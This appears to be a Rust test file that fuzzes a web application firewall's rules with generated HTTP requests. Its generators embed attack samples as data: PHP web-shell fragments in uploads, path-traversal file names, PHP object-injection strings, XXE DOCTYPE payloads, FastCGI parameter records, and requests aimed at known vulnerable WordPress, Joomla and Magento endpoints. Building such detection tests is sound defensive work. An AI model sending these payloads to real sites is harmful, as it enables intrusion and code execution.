//! The rules on a request's fields and on a request as a whole (`src/batch.rs`,
//! `src/customizer.rs`, `src/magento.rs`, `src/nested.rs`, `src/objects.rs`, `src/origin.rs`, `src/plugins.rs`, `src/posted.rs`,
//! `src/upload.rs`): by hand, and with
//! `CFM_WAF_LUA` (`make test-rust`) against CFM's own `check()` with these rules alone, on
//! made-up requests, and `fixtures/requests.tsv` (its answers, recorded;
//! `CFM_WAF_LUA_RECORD=1` writes it anew, CFM's tests hold copies).
use cfm_waf::{Answer, Asked, RuleSet};
use std::cell::RefCell;
use std::collections::BTreeMap;

#[allow(dead_code)]
mod lua;

/// Asked for a number in the middle of a call that is asked for another.
struct Gen(RefCell<lua::Gen>);

impl Gen {
    fn next(&self, n: usize) -> usize {
        self.0.borrow_mut().next(n)
    }
}

macro_rules! rules {
    ($($id:literal)*) => { [$(($id, include_str!(concat!("fixtures/rule-", $id, ".json")))),*] };
}
const RULES: [(u32, &str); 47] = rules!(329 333 440 503 530 10001 10002 10003 10004 10005 10006 10007 10008 10009 10010 10011
    10013 10014 10016 10017 10018 10019 10020 10021 10022 10024 10025 10026 10027 10028 10029 10030 10031 10033 10034 10035
    10036 10037 10038 10039 10040 10041 10042 10043 10044 338 10045);

fn load(rules: &[&str]) -> RuleSet {
    let s = RuleSet::load(format!(r#"{{"version": 1, "rules": [{}]}}"#, rules.join(",")).as_bytes());
    assert!(s.error.is_none() && s.not_loaded.is_empty(), "{}", s.summary());
    s
}

/// What the caller says of a body it does not give.
#[derive(Clone, Copy, Debug, Default, PartialEq)]
enum Body {
    #[default]
    Given,
    Later,
    Unread,
    /// it has one, of a length the request does not say
    Unmeasured,
}

#[derive(Clone, Default)]
struct Req {
    method: &'static str,
    uri: Vec<u8>,
    /// as it was sent, where it is not the same
    raw: Option<Vec<u8>>,
    query: Vec<u8>,
    body: Vec<u8>,
    headers: Vec<(&'static str, Vec<u8>)>,
    is: Body,
}

impl std::fmt::Debug for Req {
    fn fmt(&self, f: &mut std::fmt::Formatter) -> std::fmt::Result {
        let show = |v: &[u8]| {
            let s = v[..v.len().min(700)].escape_ascii().to_string();
            if v.len() > 700 { format!("{s}.. ({})", v.len()) } else { s }
        };
        write!(f, "{} {} ? {} body {} {:?}", self.method, show(&self.uri), show(&self.query), show(&self.body), self.is)?;
        if let Some(r) = &self.raw {
            write!(f, " raw {}", show(r))?;
        }
        self.headers.iter().try_for_each(|(k, v)| write!(f, " | {k}: {}", show(v)))
    }
}

/// CFM's `body_budget`, which it tells the engine.
fn budget(headers: &[(&str, Vec<u8>)]) -> usize {
    let of = |ct: &Vec<u8>| {
        let ct = String::from_utf8_lossy(ct).to_lowercase();
        match () {
            _ if ct.contains("multipart/form-data") => 16384,
            _ if ct.contains("application/x-www-form-urlencoded") => 8192,
            _ if ct.contains("/json") || ct.contains("+json") => 32768,
            _ if ct.contains("/xml") || ct.contains("+xml") => 16384,
            _ => 2048,
        }
    };
    let mut types = headers.iter().filter(|h| h.0.eq_ignore_ascii_case("content-type"));
    types.find(|h| !h.1.trim_ascii().is_empty()).map_or(2048, |h| of(&h.1))
}

fn ask(s: &RuleSet, r: &Req) -> Answer {
    let headers: Vec<(&[u8], &[u8])> = r.headers.iter().map(|(k, v)| (k.as_bytes(), &v[..])).collect();
    let cookie = r.headers.iter().find(|h| h.0 == "Cookie" && !h.1.is_empty()).map(|h| &h.1[..]);
    let q = Asked {
        method: r.method.as_bytes(),
        uri: Some(&r.uri),
        raw_uri: Some(r.raw.as_deref().unwrap_or(&r.uri)),
        query: Some(&r.query),
        host: Some(b"example.gr"),
        cookie,
        body: Some(&r.body),
        body_budget: budget(&r.headers),
        body_deferred: r.is == Body::Later,
        body_unread: r.is == Body::Unread,
        body_unmeasured: r.is == Body::Unmeasured,
        headers: &headers,
        ..Asked::default()
    };
    let (a, each) = (s.ask(&q), s.ask_each(&q, cfm_waf::request::BUDGET));
    // the look says of none that it could match that it cannot
    assert_eq!(format!("{:?}", a.hits), format!("{:?}", each.hits), "{r:?}");
    assert!(a.unread.is_empty() && a.faults.is_empty(), "{a:?} {r:?}");
    a
}

/// The answer as the twin's: `<id>=<tag>`, a number that says something, a value in hex.
fn told(a: &Answer) -> String {
    // 10011's is only one where the request is not 10042's
    let mut all: Vec<_> = a.hits.iter().filter(|h| !(h.id == 10011 && h.number == 1)).map(|h| {
        let number = match h.number {
            0 => String::new(),
            n if h.id == 10033 => format!("/{n}"),
            _ => "/1".into(),
        };
        let value = if matches!(h.id, 503 | 10034..=10036) && !h.value.is_empty() { format!("!{}", lua::hex(&h.value)) } else { String::new() };
        format!("{}={}{number}{value}", h.id, h.tag)
    }).collect();
    all.sort();
    all.join(" ")
}

/// As `lua_twins.lua` reads it: each value behind its length.
fn sent(r: &Req) -> Vec<u8> {
    let is: &[u8] = match r.is {
        Body::Given => b"",
        Body::Later => b"later",
        Body::Unread => b"unread",
        Body::Unmeasured => b"unmeasured",
    };
    let mut all: Vec<&[u8]> = vec![is, &r.body, r.method.as_bytes(), &r.uri, r.raw.as_deref().unwrap_or(&r.uri), &r.query];
    all.extend(r.headers.iter().flat_map(|(k, v)| [k.as_bytes(), v]));
    all.iter().flat_map(|v| [format!("{}:", v.len()).as_bytes(), v].concat()).collect()
}

const NAMES: [&str; 17] = [
    "Content-Type", "Cookie", "Referer", "User-Agent", "Host", "Content-Length", "Transfer-Encoding", "X-WP-Nonce",
    "X-HTTP-Method-Override", "Sec-Fetch-Site", "Sec-Fetch-Mode", "Sec-Fetch-Dest", "Sec-Fetch-User", "Sec-Purpose", "Origin",
    "Accept", "X-Requested-With",
];
const METHODS: [&str; 7] = ["GET", "POST", "HEAD", "PUT", "PATCH", "DELETE", "OPTIONS"];
const FORM: &str = "application/x-www-form-urlencoded";
const LOGIN: &str = "wordpress_logged_in_0a1b=x%7C1";

fn pick<'a>(g: &Gen, l: &[&'a str]) -> &'a str {
    l[g.next(l.len())]
}

/// One of the first, and now and then one of the others.
fn mostly<'a>(g: &Gen, of: &[&'a str], other: &[&'a str]) -> &'a str {
    if g.next(4) == 0 { pick(g, other) } else { pick(g, of) }
}

fn base64(v: &[u8]) -> Vec<u8> {
    let d = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = Vec::new();
    for c in v.chunks(3) {
        let n = c.iter().fold(0, |n, &b| n << 8 | usize::from(b)) << (8 * (3 - c.len()));
        out.extend((0..=c.len()).map(|i| d[n >> (18 - 6 * i) & 63]));
        out.extend(&b"=="[c.len() - 1..]);
    }
    out
}

/// In one of the ways a form's text is sent.
fn encoded(g: &Gen, v: &[u8]) -> Vec<u8> {
    let way = g.next(8);
    let mut out = Vec::new();
    for &c in v {
        let plain = c.is_ascii_alphanumeric() || b"-_.".contains(&c);
        let hex = match way {
            0 => true,
            1 => g.next(4) == 0,
            2 | 3 => b"&=+%# ".contains(&c),
            _ => !plain,
        };
        match c {
            b' ' if g.next(2) == 0 => out.push(b'+'),
            _ if hex && g.next(8) == 0 => out.extend(format!("%{c:02x}").bytes()),
            _ if hex => out.extend(format!("%{c:02X}").bytes()),
            _ => out.push(c),
        }
    }
    out
}

type Fields = Vec<(Vec<u8>, Vec<u8>)>;

fn f(name: &str, value: &str) -> (Vec<u8>, Vec<u8>) {
    (name.into(), value.into())
}

fn pairs(g: &Gen, all: &Fields) -> Vec<u8> {
    let one = |g: &Gen, (n, v): &(Vec<u8>, Vec<u8>)| {
        let name = if g.next(3) == 0 { encoded(g, n) } else { n.clone() };
        [&name[..], if v.is_empty() && g.next(2) == 0 { b"" } else { b"=" }, &encoded(g, v)].concat()
    };
    let all: Vec<_> = all.iter().map(|p| one(g, p)).collect();
    all.join(&b"&"[..])
}

fn parts(g: &Gen, all: &Fields) -> Vec<u8> {
    let nl = pick(g, &["\r\n", "\r\n", "\r\n", "\n"]);
    let mut out = Vec::new();
    for (n, v) in all {
        let quote = pick(g, &["\"", "\"", "\"", "'", ""]);
        let more = pick(g, &["", "", "", "; filename=\"a.txt\"", "\r\nContent-Type: text/plain", "; filename=\"\""]);
        let name = [quote.as_bytes(), n, quote.as_bytes()].concat();
        out.extend(format!("--x{nl}Content-Disposition: form-data; name=").bytes());
        out.extend(name);
        out.extend(format!("{more}{nl}{nl}").bytes());
        out.extend(v);
        out.extend(nl.bytes());
    }
    if g.next(6) > 0 {
        out.extend(format!("--x--{nl}").bytes());
    }
    out
}

/// The fields in the query, in a form or in parts, with others around them.
fn fill(g: &Gen, r: &mut Req, mut all: Fields) {
    for _ in 0..[0, 0, 1, 2][g.next(4)] {
        let at = g.next(all.len() + 1);
        let other = f(pick(g, &["a", "id", "b[c]", "_wpnonce", "page"]), pick(g, &["1", "", "x y", "a&b=c", "%25"]));
        all.insert(at, other);
    }
    if g.next(12) == 0 && !all.is_empty() {
        let twice = all[g.next(all.len())].clone();
        all.push(twice);
    }
    let post = r.method.eq_ignore_ascii_case("POST");
    let (mut query, mut body) = (Vec::new(), Vec::new());
    let way = if post { g.next(8) } else { 0 };
    for p in all {
        let q = match way {
            0 => true,
            1 => g.next(2) == 0,
            _ => false,
        };
        if q { query.push(p) } else { body.push(p) }
    }
    if !query.is_empty() {
        r.query = pairs(g, &query);
    }
    if body.is_empty() && !post {
        return;
    }
    if g.next(3) == 0 {
        r.body = parts(g, &body);
        r.headers.push((NAMES[0], pick(g, &["multipart/form-data; boundary=x", "Multipart/Form-Data; boundary=\"x\""]).into()));
    } else {
        r.body = pairs(g, &body);
        r.headers.push((NAMES[0], pick(g, &[FORM, FORM, FORM, "application/x-www-form-urlencoded; charset=UTF-8", "text/plain"]).into()));
    }
}

fn req(g: &Gen, of: &[&'static str], uri: &str) -> Req {
    let method = if g.next(10) == 0 { METHODS[g.next(METHODS.len())] } else { pick(g, of) };
    Req { method, uri: uri.into(), ..Req::default() }
}

fn login(g: &Gen, r: &mut Req, one_in: usize) {
    if g.next(one_in) == 0 {
        let c = pick(g, &[LOGIN, "a=1; wordpress_logged_in_ab=1", "Wordpress_Logged_In_=1", "a=wordpress_logged_in_"]);
        r.headers.push(("Cookie", c.into()));
    }
}

fn object(g: &Gen) -> Vec<u8> {
    let s = [
        "O:8:\"stdClass\":0:{}", "a:1:{i:0;O:1:\"x\":0:{}}", "C:3:\"abc\":0:{}", "o:+8:\"a\"", "O:8:", "O:8%3a%22", "oc:1:\"", "O:123:\"a\"", "E:3:\"A:b\";",
        "R:2;", "a:1:{s:1:\"a\";s:2:\"bc\";}", "O%3a4%3a%22", "no:1:\"x\"", "O::\"", "c:0:\"",
    ];
    let v = pick(g, &s).as_bytes().to_vec();
    match g.next(4) {
        0 | 1 => v,
        2 => {
            let mut v = [&v[..], b":0:{}abcdef"].concat();
            v.truncate(9 + g.next(16));
            base64(&v)
        }
        _ => {
            let mut b = base64(&v);
            b.retain(|&c| c != b'=');
            if g.next(3) == 0 { [b"x", &b[..]].concat() } else { b }
        }
    }
}

/// A multipart body of whole parts: a name, a file's name and content.
type Part<'a> = (&'a str, Option<&'a str>, Vec<u8>);

fn multipart(g: &Gen, r: &mut Req, all: &[Part]) {
    let nl = pick(g, &["\r\n", "\r\n", "\r\n", "\n"]);
    for (name, file, v) in all {
        let file = file.map_or(String::new(), |f| format!("; filename={0}{f}{0}", pick(g, &["\"", "\"", "\"", "'"])));
        let more = pick(g, &["", "", "\r\nContent-Type: image/png"]);
        r.body.extend(format!("--x{nl}Content-Disposition: form-data; name=\"{name}\"{file}{more}{nl}{nl}").bytes());
        r.body.extend(v);
        r.body.extend(nl.bytes());
    }
    if g.next(6) > 0 {
        r.body.extend(format!("--x--{nl}").bytes());
    }
    let ct = mostly(g, &["multipart/form-data; boundary=x"], &["Multipart/Form-Data; boundary=\"x\"", "multipart/form-data;boundary=x, a", "multipart/form-data", "multipart/mixed; boundary=x", FORM, ""]);
    r.headers.push(("Content-Type", ct.into()));
    length(g, r, 12);
}

/// What it says of its length, one time in `n` a wrong one, or none.
fn length(g: &Gen, r: &mut Req, n: usize) {
    let more = match g.next(n) {
        0 => 10 + g.next(100_000),
        1 => return,
        _ => 0,
    };
    r.headers.push(("Content-Length", (r.body.len() + more).to_string().into()));
}

fn zip(g: &Gen) -> Vec<u8> {
    let name = mostly(g, &["a.php", "x/b.phtml", "c.PHP7", "a/.htaccess"], &["a.svg", "a.php.txt", "", "icons.css"]);
    let n = [name.len() as u8, 0];
    let entry = |sign: &[u8], before: usize, after: usize| [sign, &vec![0; before - 4], &n, &vec![0; after - before - 2], name.as_bytes(), b"data"].concat();
    let mut v = Vec::new();
    if g.next(4) > 0 {
        v.extend(entry(b"PK\x03\x04", 26, 30));
    }
    if g.next(2) == 0 {
        v.extend(entry(b"PK\x01\x02", 28, 46));
    }
    v
}

const FILES: [&str; 14] = ["a.php", "a.php", "b.phtml", "a.PHP5", "x.phar", ".htaccess", "a.php.jpg", "a.png", "a.png", "font.zip", "a.php ", "a.asp;.jpg", "", "../a.jpg"];

fn content(g: &Gen) -> Vec<u8> {
    match g.next(6) {
        0 => zip(g),
        1 => pick(g, &["<?php echo 1;", "GIF89a<?= $_GET[1]", "<% eval %>", "<jsp:x", "push graphic-context", "<? $_POST[0]", "<script language='php'>$_REQUEST", "$_FILES", "<?xml $_get"]).into(),
        2 => [&vec![b'y'; 1900 + g.next(200)][..], b"<? $_POST[0]"].concat(),
        _ => b"\x89PNG..".to_vec(),
    }
}

/// The endpoints that keep what they are sent.
fn kept(g: &Gen, id: u32) -> Req {
    let (uri, query, field) = match id {
        10001 => (mostly(g, &["/wp-content/plugins/simple-file-list/ee-upload-engine.php", "/wp-content/plugins/Simple-File-List/ee-file-engine.php"], &["/simple-file-list/x.php", "/ee-upload-engine.php"]), "", ("eeSFL_ID", "1")),
        10002 => (mostly(g, &["/index.php"], &["/com_jce/profiles.import", "/com_jce"]), mostly(g, &["option=com_jce&task=profiles.import", "option=COM_jce&task=Profiles.Import", "option=com_jce"], &["option=com_content", ""]), ("task", "profiles.import")),
        10014 => (mostly(g, &["/index.php"], &["/component/com_sppagebuilder/"]), mostly(g, &["option=com_sppagebuilder&task=asset.uploadCustomIcon", "option=com_sppagebuilder"], &["option=com_content", ""]), ("task", "asset.uploadFont")),
        10003 => (mostly(g, &["/wp-admin/admin-ajax.php"], &["/wp-admin/admin-post.php", "/Admin-Ajax.PHP"]), mostly(g, &["", "action=nf_fu_upload"], &["action=x"]), ("action", "nf_fu_upload")),
        _ => (mostly(g, &["/wp-admin/admin-ajax.php"], &["/wp-admin/admin-post.php", "/Admin-Ajax.PHP"]), mostly(g, &["", "action=elementor_pro_forms_send_form"], &["action=x"]), ("action", "elementor_pro_forms_send_form")),
    };
    let mut r = req(g, &["POST"], uri);
    r.query = query.into();
    let mut all: Vec<Part> = Vec::new();
    if g.next(5) > 0 {
        all.push((field.0, None, field.1.into()));
    }
    if g.next(3) == 0 {
        let v = pick(g, &["../../x.php", "..\\x", "a.jpg", "%2E%2e/x", "..%2fx", "a..b", ".."]);
        if g.next(2) == 0 {
            // as a form's, or as text that looks like one
            r.query.extend(format!("&image_jpg={v}").bytes());
        }
        all.push((pick(g, &["image_jpg", "image_jpg", "Image_JPG", "image_jpg2"]), None, v.into()));
    }
    if g.next(4) == 0 {
        all.push(("eeFileAction", None, pick(g, &["Rename|a.php", "Rename|a.phtml&", "Rename|a.phpx", "a.png", "a.pht", "x.phar"]).into()));
    }
    for _ in 0..1 + g.next(2) {
        all.push(("file", Some(pick(g, &FILES)), content(g)));
    }
    if id == 10001 && g.next(3) == 0 {
        r.body = pairs(g, &vec![f("eeFileOld", "a.png"), f("eeFileAction", pick(g, &["Rename|a.php", "Rename|a.png", "x.Pht", "x.php5x"]))]);
        r.headers.push(("Content-Type", FORM.into()));
    } else {
        multipart(g, &mut r, &all);
    }
    r
}

fn font(g: &Gen) -> Req {
    let mut r = req(g, &["POST"], mostly(g, &["/wp-admin/admin-ajax.php"], &["/wp-admin/admin.php", "/WP-admin/Admin-ajax.php"]));
    let action = mostly(g, &["add_custom_font"], &["Add_Custom_Font", "add_custom", "x", ""]);
    let mut all: Vec<Part> = vec![("a", None, b"1".to_vec())];
    match g.next(4) {
        0 => r.query = pairs(g, &vec![f("action", action)]),
        1 => {}
        _ => all.push(("action", None, action.into())),
    }
    all.push(("file", Some(pick(g, &["font.zip", "a.zip", "a.php"])), if g.next(3) > 0 { zip(g) } else { content(g) }));
    if g.next(4) == 0 {
        r.body = pairs(g, &vec![f("action", action), f("name", "x")]);
        r.headers.push(("Content-Type", FORM.into()));
        length(g, &mut r, 6);
    } else {
        multipart(g, &mut r, &all);
    }
    login(g, &mut r, 3);
    r
}

/// Bodies in parts, as nobody writes them.
fn odd_parts(g: &Gen, id: u32) -> Req {
    let mut r = req(g, &["POST"], pick(g, &["/", "/index.php"]));
    let long = "b".repeat([20, 5113, 5114, 5115, 5120][g.next(5)]);
    let boundary = match g.next(12) {
        0 if id == 10033 => &long[..],
        1 => "y",
        _ => "x",
    };
    let nl = pick(g, &["\r\n", "\n"]);
    let way = g.next(8);
    let head = |file: &str, name: &str, more: &str| format!("--{boundary}{nl}Content-Disposition: form-data; name=\"{name}\"{file}{more}{nl}{nl}");
    let b = &mut r.body;
    if id == 10021 {
        match way {
            0 | 1 => {
                let lines: String = (0..11 + g.next(8)).map(|i| format!("{nl}X-{i}: y")).collect();
                b.extend(head(pick(g, &["", "; filename=\"\""]), "a", &lines).bytes());
            }
            2 => b.extend(head(pick(g, &["", "; filename=\"\"", "; filename=\"a\""]), &format!("a{}", "[".repeat([15, 16, 17, 31, 32, 33][g.next(6)])), "").bytes()),
            3 | 4 => (0..124 + g.next(8)).for_each(|_| b.extend(head("; filename=\"\"", "a", "").bytes())),
            // openings that share what is behind them
            5 | 6 => {
                let n = 2 + g.next(if way == 5 { 8 } else { 60 });
                (0..n).for_each(|_| b.extend(format!("--{boundary}{nl}Content-Disposition: a{nl}").bytes()));
                b.extend(vec![b'y'; g.next(8000)]);
            }
            _ => b.extend(head("", "a", "").bytes()),
        }
        b.extend(format!("v{nl}--{boundary}--").bytes());
    } else {
        for _ in 0..[0, 0, 1, 2, 21][g.next(5)] {
            b.extend(head(pick(g, &["", "; filename=\"a\"", "; filename=\"\""]), "a", "").bytes());
            b.extend(format!("v{nl}").bytes());
        }
        if way > 0 {
            // a part PHP stops at: neither a name nor a file name
            b.extend(format!("--{boundary}{nl}{}{nl}{nl}", pick(g, &["Content-Disposition: form-data", "Content-Disposition: x; a=b", "Content-Disposition: form-data; Name=a", "Content-Type: a"])).bytes());
        }
        b.extend(vec![b'z'; [0, 1, 7, 100, 5100, 5119, 5120, 5121, 9000][g.next(9)]]);
        b.extend(pick(g, &["", " \r\n", "\r\n\r\n", "\t"]).bytes());
        if g.next(3) > 0 {
            b.extend(format!("--{boundary}--{}", pick(g, &["", "\r\n", " \0", "x"])).bytes());
        }
        if way == 7 && g.next(2) == 0 {
            *b = pick(g, &[" ", "\r\n", "x", "\t\x0b"]).into();
        }
    }
    let ct = match g.next(10) {
        0 => pick(g, &["multipart/form-data", "multipart/form-data; boundary=", "multipart/form-data; boundary=\"\"", "multipart/form-data;boundary", "multipart/form-dataa; boundary=x"]).to_string(),
        1 => format!("multipart/form-data, x; boundary=\"{boundary}\""),
        _ => format!("multipart/form-data; boundary={}", if boundary == "y" { "x" } else { boundary }),
    };
    r.headers.push(("Content-Type", ct.into()));
    length(g, &mut r, 14);
    r
}

fn progress(g: &Gen) -> Req {
    let mut r = req(g, &["POST"], "/index.php");
    let name = mostly(g, &["PHP_SESSION_UPLOAD_PROGRESS", "PHP_SESSION_UPLOAD_PROGRESS", "php_session_Upload_progress"], &["PHP.SESSION.UPLOAD.PROGRESS", "PHP_SESSION_UPLOAD_PROGRESS[]", " PHP_SESSION_UPLOAD_PROGRESS", "PHP_SESSION"]);
    let file = (g.next(4) == 0).then_some("a.png");
    multipart(g, &mut r, &[("a", None, b"1".to_vec()), (name, file, b"x".to_vec())]);
    const FROM: [&str; 16] = [
        "https://example.gr/", "https://example.gr", "https://example.gr:444/a", "https://www.example.gr/a", "https://m.www.example.gr", "https://other.gr/", "https://xexample.gr",
        "https://EXAMPLE.gr/", "null", "NULL", "", "example.gr", "https://a.b.example.gr", "https://gr/", "http://u@example.gr/", "https://sub.other.gr",
    ];
    if g.next(3) > 0 {
        r.headers.push(("Referer", pick(g, &FROM).into()));
    }
    if g.next(3) > 0 {
        r.headers.push(("Origin", pick(g, &FROM).into()));
    }
    if g.next(3) > 0 {
        r.headers.push(("Sec-Fetch-Site", pick(g, &["same-origin", "same-site", "Same-Site", "cross-site", "none", ""]).into()));
    }
    if g.next(3) == 0 {
        r.headers.push(("Host", pick(g, &["example.gr", "Example.gr:8080", "www.example.gr", "shop.example.gr", "a.b.example.gr", "example.gr.", "", "other.gr"]).into()));
    }
    r
}

fn records(g: &Gen) -> Req {
    let mut r = req(g, &["POST"], "/");
    let any = |g: &Gen, of: u8, not: u8| if g.next(8) == 0 { not } else { of };
    r.body = vec![b'a'; g.next(20)];
    if g.next(2) == 0 {
        let pad = [0, 0, 3, 200][g.next(4)];
        let begin = [any(g, 1, 0), any(g, 1, 2), any(g, 0, 9), 1, any(g, 0, 1), any(g, 8, 7), pad, 0, any(g, 0, 1), any(g, 1 + g.next(3) as u8, [0, 4][g.next(2)]), 0, 0, 0, 0, 0, 0];
        r.body.extend(begin);
        r.body.extend(vec![b'p'; pad as usize]);
        r.body.extend([any(g, 1, 0), any(g, 4, 5), 0, 1]);
    } else {
        let name = mostly(g, &["SCRIPT_FILENAME", "PATH_TRANSLATED", "PHP_ADMIN_VALUE", "REMOTE_ADDR"], &["REMOTE_HOST", "Remote_Addr"]);
        let n = name.len() as u8;
        match g.next(4) {
            0 | 1 => r.body.extend([any(g, n, n + 1), any(g, 9, 128)]),
            2 => r.body.extend([0, any(g, n, n - 1), any(g, 128, 1), 0, 1, 2]),
            _ => r.body.extend([b'&', b'=']),
        }
        r.body.extend(name.bytes());
        r.body.extend(b"value");
    }
    r.body.truncate(r.body.len() - if g.next(10) == 0 { g.next(4).min(r.body.len()) } else { 0 });
    r.headers.push(("Content-Type", pick(g, &[FORM, "text/plain", "application/octet-stream"]).into()));
    r
}

/// A body PHP is sent that says no length.
fn endless(g: &Gen) -> Req {
    let mut r = req(g, &["POST"], "/");
    let ct = mostly(g, &["multipart/form-data; boundary=x", "Multipart/Form-Data"], &[FORM, "multipart/form-data-x", "text/plain; multipart/form-data", "", "multipart/mixed"]);
    r.headers.push(("Content-Type", ct.into()));
    r.is = if g.next(8) == 0 { [Body::Given, Body::Later, Body::Unread][g.next(3)] } else { Body::Unmeasured };
    if g.next(2) == 0 {
        r.headers.push(("Transfer-Encoding", "chunked".into()));
    }
    r
}

/// A key as Magento finds it in any case, with an `_` or without.
fn key(g: &Gen, name: &str) -> String {
    let mut out = String::new();
    for c in name.chars() {
        match g.next(24) {
            0 => out.extend(['_', c]),
            1 => out.extend(c.to_uppercase()),
            2 if g.next(12) == 0 => {}
            _ => out.push(c),
        }
    }
    out
}

const XML: &str = "application/xml";

/// A call of Magento's web API.
fn magento(g: &Gen, id: u32) -> Req {
    let soap = g.next(3) == 0;
    let uri = match soap {
        true => mostly(g, &["/soap/default", "/soap", "/shop/soap/", "/SOAP//all"], &["/soaps", "/soap.html", "/a"]).to_string(),
        false => format!("{}{}", mostly(g, &["/rest/V1", "/rest/default/V1", "/rest/all/async/bulk/v1", "/shop/REST//all/V2"], &["/rest", "/rest/V", "/V1", "/rest/V1/V2", "/v1/rest"]),
            pick(g, &["/guest-carts/a1/items", "/guest-carts/a1/items/", "/carts/mine/items", "/carts/mine/items/5", "/carts/12/items", "/carts/mine", "/carts/12", "/carts//items", "/guest-carts/a/items/", "/orders",
                "/guest-carts/x/estimate-shipping-methods", "/orders/v3/carts/mine/items", "/Guest-Carts/a/Items", "/v2/orders/1/items", "/customers"])),
    };
    let mut r = req(g, if soap { &["POST", "POST", "GET", "DELETE"] } else { &["POST", "POST", "PUT", "PATCH"] }, &uri);
    if g.next(6) == 0 {
        r.raw = Some(pick(g, &["/rest/V1/guest-carts/a/items?x", "/x/../rest/V1/carts/mine", "/%72est/V1", "/soap/x#a", "/"]).into());
    }
    if soap && g.next(5) > 0 {
        r.query = pick(g, &["services=quoteGuestCartItemRepositoryV1", "wsdl&services=salesOrderRepositoryV1,quoteCartRepositoryV1", "services=salesOrderV1", "Services=QUOTECARTITEMREPOSITORYV1", "services=", "services[]=quoteCartRepository"]).into();
    }
    let names: &[&str] = match (id, g.next(8)) {
        (_, 0) => &["custom_options", "file_info"],
        (10027 | 10028, _) => &["custom_options", "extension_attributes", "file_info", "base64_encoded_data"],
        (10038, 1..=3) => &["address", "sourceData"],
        (10041, 1..=5) => &["address", "sessionConfig"],
        _ => &["address"],
    };
    let names: Vec<String> = names.iter().map(|n| key(g, n)).collect();
    let xml = [
        "<!DOCTYPE r SYSTEM \"http://a/x.dtd\">", "<!doctype r [<!ENTITY a \"b\">]>", "<!DOCTYPE html>", "<!DOCTYPE html PUBLIC \"-//W3C//DTD\" \"http://www.w3.org/TR/x.dtd\">",
        "<!DOCTYPE html PUBLIC \"-//W3C//DTD\" \"https://a/www.w3.org/\">", "<!DOCTYPE r PUBLIC 'a''b'>", "<!DOCTYPE  a\tSYSTEM\"x\">", "<!DOCTYPE SYSTEM 'x'>", "<! ENTITY x>", "<!DOCTYPE <!DOCTYPE SYSTEM ' ",
        "a<b & c", "<!DOCTYPE r PUBLIC \"a\" >", "<!DOCTYPE a[ SYSTEM 'x'>", "<!DOCTYPE r public\"a\"\"http://www.w3.org/\">", "<!--x-->",
    ];
    let way = g.next(10);
    let text = if g.next(3) > 0 || id != 10038 { "x" } else { pick(g, &xml) };
    let media = if soap || way < 3 {
        // XML
        let mut v = names.iter().rev().fold(text.to_string(), |v, n| match g.next(4) {
            0 => format!("<ns:{n} a=\"1\">{v}</ns:{n}>"),
            1 => format!("<item {n} = \"1\" b=''>{v}</item>"),
            2 => format!("<{n}>{v}</ {n}>"),
            _ => format!("< {n}\n>{v}</{n}>"),
        });
        if g.next(4) == 0 {
            let of = [("<!", "&lt;!"), ("<!", "&#60;!"), ("<!", "&#x3C;!"), ("<!", "&amp;lt;!"), ("\"", "&quot;"), ("<!", "&#0060;!"), ("<!", "&#188;!"), ("<!", "&#99999999999999999999;!")][g.next(8)];
            v = v.replace(of.0, of.1);
        }
        if g.next(6) == 0 {
            v = format!("{}{v}", pick(g, &xml));
        }
        if id == 10028 && g.next(6) == 0 {
            v = format!("{}{v}", pick(g, &["<!DOCTYPE a [<!ENTITY b \"c\">]>", "<!entity", "<!\n Entity x", "<!--ENTITY-->", "<!ENTIT"]));
        }
        if soap && g.next(5) == 0 {
            v.push_str(pick(g, &["<a xsi:type=\"ns:Map\">", "<a xsi:TYPE = 'apache:map '", "<a xsi:type=\"Mapx\">", "<a type=\"x:Map\">", "<a x:type=\"a\" y:type='map'>"]));
        }
        r.body = format!("{}{v}", pick(g, &["", "", "<?xml version=\"1.0\"?>", " \n", "\u{feff}", "<?xml version='1.0' encoding='UTF-16'?>", "<?XML encoding = \"iso-8859-7\"?>", "<?xml encoding=\"windows-1253\"?>",
            "<?xml encoding=\"cp037\"?>", "<?xml encoding=\"UTF-7\"", "x", "<?xml encoding=x encoding='koi8-r'?>"])).into();
        mostly(g, &["text/xml", XML, "application/soap+xml; charset=utf-8"], &[FORM, "text/plain", "application/json+xml", ""])
    } else if way < 8 {
        let mut v = text.replace('\\', "\\\\").replace('"', "\\\"");
        if g.next(3) == 0 {
            let of = [("<", "\\u003C"), ("<", "\\u003c"), (" ", "\\u0020"), (" ", "\\t"), (" ", "\\u0009"), ("!", "\\u0000!"), ("D", "\\u0044"), ("\\\"", "\\u0022")][g.next(8)];
            v = v.replace(of.0, of.1);
        }
        let mut v = names.iter().rev().fold(format!("\"{v}\""), |v, n| {
            let n = if g.next(5) == 0 { n.replace(['o', 'e'], "\\u006f") } else { n.clone() };
            format!("{{\"{n}\"{}{v}}}", pick(g, &[":", " : ", ":", "\n:", ","]))
        });
        if g.next(8) == 0 {
            v = format!("[\"a\\\"b\", \"c\\\\\", {v}]");
        }
        r.body = v.into();
        mostly(g, &["application/json", "application/json; charset=utf-8"], &[FORM, "text/plain", "application/vnd.api+json", XML, ""])
    } else {
        let name = names.iter().skip(1).fold(names[0].clone(), |v, n| format!("{v}[{n}]"));
        let name = if g.next(3) == 0 { format!("a[{name}") } else { format!("cartItem[{name}]") };
        if g.next(3) == 0 {
            r.query.extend([&b"&"[..], &encoded(g, name.as_bytes()), b"=1"].concat());
        } else if g.next(3) == 0 {
            multipart(g, &mut r, &[(&name, None, b"1".to_vec())]);
            return r;
        } else {
            r.body = pairs(g, &vec![f("a", "1"), f(&name, "x")]);
        }
        FORM
    };
    r.headers.push(("Content-Type", media.into()));
    if g.next(12) == 0 {
        let at = g.next(r.body.len() + 1);
        r.body.insert(at, 0);
    }
    // more often cut where that is what the rule looks at
    length(g, &mut r, if id == 10028 { 4 } else { 10 });
    if g.next(8) == 0 {
        r.body.clear();
        if g.next(2) == 0 {
            r.headers.push(("Transfer-Encoding", pick(g, &["chunked", ""]).into()));
        }
    }
    if g.next(16) == 0 {
        r.is = [Body::Later, Body::Unread][g.next(2)];
        r.body.clear();
    }
    r
}

fn address(g: &Gen, id: u32) -> Req {
    let route = if id == 10040 { g.next(8) == 0 } else { g.next(8) > 0 };
    let uri = match route {
        true => pick(g, &["/customer/address_file/upload", "/customer/address_file/upload/", "/index.php/customer/Address_File/upload/a/b"]),
        false => pick(g, &["/", "/customer/address_file/uploads", "/customer/address_file/uploadx/customer/address_file/upload", "/a.php"]),
    };
